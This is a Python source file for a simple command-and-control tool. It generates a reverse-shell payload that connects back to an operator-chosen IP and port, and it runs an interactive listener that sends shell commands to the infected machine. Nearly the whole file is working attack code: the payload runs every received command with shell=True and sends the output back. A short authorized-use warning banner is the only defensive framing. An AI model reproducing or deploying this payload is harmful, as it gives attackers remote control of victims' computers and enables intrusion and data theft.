# -----------------------------------------------------
# NOTICE: THIS IS THE OLD COMMANDER.py ONE-FILE VERSION
# -----------------------------------------------------
try:
    import socket, argparse
    from colorama import Fore
except ModuleNotFoundError:
    print('Colorama not found! Please install colorama!')
init(autoreset=True)

parser = argparse.ArgumentParser(description="A command and control server tool")

parser.add_argument('-p', '--port', type=int, default=8000, help='The port you want to listen on')
parser.add_argument('-P', '--payload', type=str, default='payload', help='The name for your payload (without extension)')
parser.add_argument('-G', '--generatepayload', action='store_true', help='Generate payload')
parser.add_argument('-i', '--ip', type=str, required=True, help='The IP the target will connect to')

args = parser.parse_args()

logo = r"""
    __   ___   ___ ___  ___ ___   ____  ____   ___      ___  ____  
   /  ] /   \ |   |   ||   |   | /    ||    \ |   \    /  _]|    \ 
  /  / |     || _   _ || _   _ ||  o  ||  _  ||    \  /  [_ |  D  )
 /  /  |  O  ||  \_/  ||  \_/  ||     ||  |  ||  D  ||    _]|    / 
/   \_ |     ||   |   ||   |   ||  _  ||  |  ||     ||   [_ |    \ 
\     ||     ||   |   ||   |   ||  |  ||  |  ||     ||     ||  .  \
 \____| \___/ |___|___||___|___||__|__||__|__||_____||_____||__|\_|
                                                                   
"""

warn = """
************************************************************
*                          WARNING                         *
************************************************************
*                                                          *
*  This tool is intended for authorized security testing   *
*  and approved penetration testing only.                  *
*                                                          *
*  Use on systems without explicit permission from the     *
*  owner is illegal and may result in criminal or civil    *
*  penalties.                                              *
*                                                          *
*  By continuing, you confirm that you are authorized      *
*  to perform these actions.                               *
*                                                          *
************************************************************
"""

payload_name = args.payload
ip = str(args.ip)
port = args.port

payload = f"""
import socket, threading, subprocess, os, time

def conn():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    try:
        s.connect((f'{ip}', {port}))
    except ConnectionRefusedError:
        time.sleep(5)
        s.connect((f'{ip}', {port}))
    while True:
        data = s.recv(8000)
        data = data.decode()
        if data.startswith('cd'):
            os.chdir(data[3:])
            s.send(f'Changed directory to {{data[3:]}}'.encode())
        else:
            try:
                output = subprocess.run([data], shell=True, capture_output=True, text=True)
            except Exception:
                s.send(f'Error: {{output.stderr}}'.encode())
            s.send(output.stdout.encode())

t = threading.Thread(target=conn, daemon=True)
t.start()
while t.is_alive():
    time.sleep(1)
"""
def main():
    print(logo)
    print(Fore.RED + warn)
def generate_payload():
    if args.generatepayload:
        with open(f'{payload_name}.py', 'w') as f:
            f.write(payload)

        print(Fore.GREEN + '[*] Payload generated')
def start_server():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    print(Fore.GREEN + f'[*] Listening on port {port}')

    s.bind(('0.0.0.0', port))

    s.listen(1)

    conn, addr = s.accept()

    print(Fore.GREEN + f'[*] Connection from {addr}')
    while True:
        try:
            command = str(input('Shell> '))
            conn.sendall(command.encode())
            output = conn.recv(3000)
            if not output:
                print(Fore.RED + '[!] Connection terminated')
                exit()
            print(output.decode())
        except ConnectionAbortedError:
            print(Fore.RED + '[!] Connection aborted')
        except ConnectionResetError:
            print(Fore.RED + '[!] Connection was reset')
main()
generate_payload()
start_server()